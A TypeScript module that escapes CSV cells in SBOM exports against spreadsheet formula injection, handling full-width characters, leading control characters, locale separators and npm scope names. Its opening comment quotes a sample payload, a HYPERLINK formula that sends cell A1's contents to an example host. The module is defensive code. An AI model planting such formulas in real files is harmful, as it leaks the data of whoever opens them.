/**
 * CSV cells for values an SBOM supplied. Every CSV export goes through
 * `csvCell`, because a spreadsheet that opens the file reads a cell starting
 * with = + - or @ as a formula (OWASP "CSV Injection"): a package name like
 * `=HYPERLINK("http://example.org/?"&A1,"click")` would run when the export
 * is opened. Such a cell gets a leading single quote, which makes it text.
 * The same holds for a leading tab, CR or LF, which spreadsheets may skip,
 * for the full-width forms of the four characters, and behind blanks and
 * control characters, which some spreadsheets drop.
 *
 * The rule applies to every place in a cell where a field can begin. The
 * files are comma-separated, but a spreadsheet set to another list separator
 * (`;` in many European locales, or a tab) splits a line there and takes no
 * notice of a quote that stands in the middle of its field; a line break
 * inside a cell then starts a line. Quoting keeps a cell together only for
 * a reader that splits at commas.
 *
 * npm scopes (`@types/node`) are names and stay as they are. Their pattern
 * leaves no room for a parenthesis, a pipe or a sheet reference, so no
 * function call, DDE link or external reference fits in one. What does fit
 * is arithmetic: `/`, `-` and `.` are name characters too, so `@a1/b1` is a
 * valid npm name and divides two cells once a spreadsheet opens the file.
 * A scope keeps its name only when none of its parts, split at those three
 * characters, reads as a cell reference (A1 or R1C1 style), a number or a
 * truth value;
 * otherwise it gets the quote like any formula. What remains can only name
 * a range a fresh workbook does not define.
 */

/** Blanks and control characters a spreadsheet may drop in front of a value, then a formula start. */
const FORMULA_START = /^[\0-\x20\x7f-\xa0\ufeff]*[=+\-@＝＋－＠]/;
/** A leading tab, CR or LF is quoted whatever follows. */
const SKIPPED_START = /^[\t\r\n]/;
const NPM_SCOPED_NAME = /^@[a-z0-9][\w.-]*\/[\w.-]+$/i;
/** A part a spreadsheet reads as a cell reference (A1: one to three letters and a row; R1C1), a number or a truth value. */
const CELL_OR_NUMBER = /^(?:[a-z]{1,3}\d+|r\d*(?:c\d*)?|c\d*|\d.*|true|false)$/i;
/** Comma and semicolon (the list separator of many locales), tab, quotes, line breaks. */
const NEEDS_QUOTES = /[",;\t\n\r]/;

/** An npm scope none of whose parts reads as a cell or a number. Linear: one split, anchored patterns. */
function isPlainScope(value: string): boolean {
  return NPM_SCOPED_NAME.test(value) && !value.slice(1).split(/[/.-]/).some((part) => CELL_OR_NUMBER.test(part));
}

/** Where a spreadsheet may split a line other than at commas: `;`, tab, CR, LF. */
const FIELD_BREAK = /[;\t\r\n]/;

const isFormula = (field: string): boolean => FORMULA_START.test(field) && !isPlainScope(field.trim());

/**
 * Quotes the formula starts behind a separator inside the text. One pass:
 * each field between two separators is looked at once.
 */
function guardInnerFields(text: string): string {
  const fields = text.split(/([;\t\r\n])/);
  // Even positions hold fields, odd ones the separator before the next.
  for (let i = 2; i < fields.length; i += 2) {
    const field = fields[i]!;
    if (!isFormula(field)) continue;
    const start = field.search(/[=+\-@＝＋－＠]/);
    fields[i] = `${field.slice(0, start)}'${field.slice(start)}`;
  }
  return fields.join('');
}

export function csvCell(value: string): string {
  const guarded = SKIPPED_START.test(value) || isFormula(value) ? `'${value}` : value;
  const text = FIELD_BREAK.test(guarded) ? guardInnerFields(guarded) : guarded;
  return NEEDS_QUOTES.test(text) ? `"${text.replaceAll('"', '""')}"` : text;
}
